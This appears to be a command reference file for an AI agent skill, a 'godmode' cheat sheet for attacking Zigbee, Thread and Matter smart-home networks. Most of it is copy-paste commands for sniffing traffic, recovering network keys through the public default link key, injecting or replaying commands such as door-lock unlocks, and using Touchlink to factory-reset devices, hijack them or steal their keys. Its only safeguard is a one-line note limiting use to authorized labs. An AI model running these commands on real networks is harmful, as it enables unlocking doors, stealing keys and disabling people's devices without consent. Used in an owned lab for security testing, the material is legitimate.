# Zigbee / Thread / Matter Command Arsenal — `godmode-zigbee-thread-matter`

Exhaustive, copy-paste set for 802.15.4 mesh IoT — Zigbee capture/key-recovery/injection (KillerBee), Touchlink/ZLL abuse (Z3sec), and Thread/Matter commissioning analysis. Authorized/owned-lab targets only; Touchlink reset/hijack factory-resets or steals devices — use `identify`/`scan` for PoC, never `reset`/`hijack` on production. `SKILL.md` holds the curated subset and the stack-selection logic — this file is the long tail. Injection hardware matters: many CC2531 firmwares sniff but inject poorly.

Legend: `<CH>` = 802.15.4 channel 11–26, `<PAN>` = PAN ID, `<addr>` = short/extended address, `<key>` = 16-byte key hex.

---

## 0. Hardware → capability map

| Radio | Sniff | Inject | Touchlink | Notes |
|---|---|---|---|---|
| **ApiMote** | ✓ | **✓ reliable** | ✓ | purpose-built for KillerBee; the reliable injector |
| **CC2531** (Zigbee USB) | ✓ | partial | partial | cheap, firmware-flashable; many fw sniff but inject poorly |
| **nRF52840** | ✓ (802.15.4 sniffer fw) | ✓ | ✓ | also does BLE/Thread; nRF 802.15.4 sniffer → Wireshark |
| **RZUSBstick** | ✓ | ✓ | ✓ | classic KillerBee radio (AT86RF230) |
| **TI LAUNCHXL / CC13xx** | ✓ | ✓ | ✓ | TI SmartRF / Ubiqua capture |
| **HackRF + scapy-radio** | ✓ | ✓ | manual | SDR path via dot15d4/zigbee layers |

```bash
zbid                    # list attached KillerBee-compatible 802.15.4 radios + device strings
```

## 1. Discovery & capture (KillerBee)

```bash
zbstumbler                               # active scan: beacons -> PAN ID, channel, stack profile
zbstumbler -c 15                         # restrict to a channel
zbdump -c 15 -w capture.pcap             # capture channel 15 to pcap (open in Wireshark)
zbdump -c 15 -f 2405000000 -w cap.pcap   # explicit frequency
zbreplay -c 15 -r capture.pcap -R 5      # replay captured frame(s) 5x (test replay protection)

# nRF52840 802.15.4 sniffer -> Wireshark extcap (pick the nRF 802.15.4 interface)
# Wireshark has native Zigbee/802.15.4/Thread dissectors.
```

Identify: PAN ID, extended PAN ID, channel, device roles (coordinator/router/end-device), and whether traffic is **APS-encrypted**.

## 2. Zigbee network-key recovery (zbdsniff)

The network key is sent in a **key-transport APS command** at join, encrypted under a **link key**. Two catastrophic defaults:
- **`ZigBeeAlliance09`** — the default pre-install TC link key on countless HA devices.
- **ZLL global link key** — leaked publicly (2015), **cannot be rotated**.

```bash
# force a rejoin (power-cycle / de-auth the device), capture the join, extract the NWK key:
zbdump -c 15 -w join.pcap                 # capture during (re)join
zbdsniff join.pcap                        # tries default/known link keys, prints the NWK key
# Wireshark alternative: Preferences -> Protocols -> ZigBee -> pre-configured keys
#   add ZigBeeAlliance09 (5A:69:67:42:65:65:41:6C:6C:69:61:6E:63:65:30:39) and the ZLL key
```

Once you hold the network key, load it into Wireshark/KillerBee to **decrypt all mesh traffic** and **forge valid APS/ZCL frames**.

## 3. ZCL command injection & replay

```bash
# with the network key, craft + inject a ZCL command via KillerBee's scapy layers (dot15d4/zigbee):
python3 - <<'PY'
from killerbee import *
# build an On/Off cluster command frame with the recovered NWK key, then:
# kb = KillerBee(); kb.set_channel(15); kb.inject(frame)
PY
# replay a captured legitimate command (no freshness -> re-executes):
zbreplay -c 15 -r lock_unlock.pcap -R 1
# target clusters: On/Off (0x0006), Level Control (0x0008), Door Lock (0x0101), IAS Zone (0x0500)
```

Zigbee APS has a frame counter, but many implementations don't reject replays robustly; with the NWK key you can also produce fresh, valid frames.

## 4. Touchlink / ZLL commissioning abuse (Z3sec)

Touchlink "authenticates" by **physical proximity (~0.2 m)**, uses **unencrypted inter-PAN frames**, and transports the network key under the **leaked ZLL global key**. Research extended the range to **30 m+ (≈130 m passive key capture)** → war-drivable.

```bash
# Z3sec (needs KillerBee + a compatible radio; subcommands vary by version — run --help)
python3 z3sec_touchlink scan -c 11                       # find ZLL/Touchlink-capable devices
python3 z3sec_touchlink identify -c 11 --target <addr>   # blink a device (proves control — safe PoC)
python3 z3sec_touchlink reset -c 11 --target <addr>      # factory-reset off its network (DESTRUCTIVE)
python3 z3sec_touchlink update -c 11 --target <addr>     # scan-request -> steal NWK key via ZLL
# hijack: move a device onto an attacker-controlled network/channel (DESTRUCTIVE)
```

Effects: remote **factory reset**, **network-key theft**, **device hijack** — all from across a wall. Affects Zigbee 3.0 products that enable optional Touchlink.

## 5. Thread — 802.15.4 + commissioning analysis

```bash
# capture 802.15.4; Thread uses 6LoWPAN/IPv6 + MLE. Passive sniffing yields nothing without PSKc.
zbdump -c 15 -w thread.pcap               # or nRF 802.15.4 sniffer -> Wireshark (Thread dissector)
# Wireshark: set the Thread network key / PSKc under Protocols -> Thread to decrypt
# Border-router interaction (OpenThread): the mesh carries real IPv6 — treat it as a net segment
#   pyspinel / wpantund / ot-ctl against an authorized border router:
ot-ctl                                     # OpenThread CLI: scan, dataset, commissioner
# commissioning = DTLS with EC-JPAKE (Commissioner: PSKc from the passphrase; Joiner: PSKd)
# attack surface: weak/guessable commissioning passphrase or PSKd, exposed PSKc in app/backups,
#   impersonable out-of-band Commissioner, border-router/OpenThread implementation bugs.
```

## 6. Matter — commissioning analysis (chip-tool)

```bash
# Matter onboarding = PASE (SPAKE2+) during commissioning, then CASE (mutual X.509) operationally.
# chip-tool (Matter SDK controller) — commission/interact in a LAB fabric:
chip-tool pairing code <node-id> <setup-payload>          # commission with the QR/manual code
chip-tool pairing ble-thread <node-id> hex:<dataset> <pin> <disc>   # Matter-over-BLE+Thread
chip-tool onoff toggle <node-id> <endpoint>               # exercise a cluster
# attack surface: setup passcode/QR/NFC onboarding payload (the crown jewel — read/sniff it),
#   open commissioning windows, multi-admin/fabric abuse, downgrade to bridged legacy Zigbee/BLE.
#   The Matter-over-BLE commissioning transport is itself attackable (see godmode-bluetooth-ble).
```

## 7. Key / fingerprint extraction helpers

```bash
zbwireshark -c 15                         # live capture straight into Wireshark
zbkey <pcap>                              # (community) scan a pcap for key material
# Wireshark decrypt once keyed: Protocols -> ZigBee (NWK key) / Thread (network key, PSKc)
```

---

## Tool index

- KillerBee — https://github.com/riverloopsec/killerbee
- Z3sec — https://github.com/IoTsec/Z3sec
- OpenThread / ot-ctl / pyspinel — https://github.com/openthread/openthread
- Matter SDK / chip-tool — https://github.com/project-chip/connectedhomeip
- Wireshark (Zigbee/802.15.4/Thread dissectors) — https://www.wireshark.org/
- scapy-radio (dot15d4/zigbee layers) — https://github.com/BastilleResearch/scapy-radio
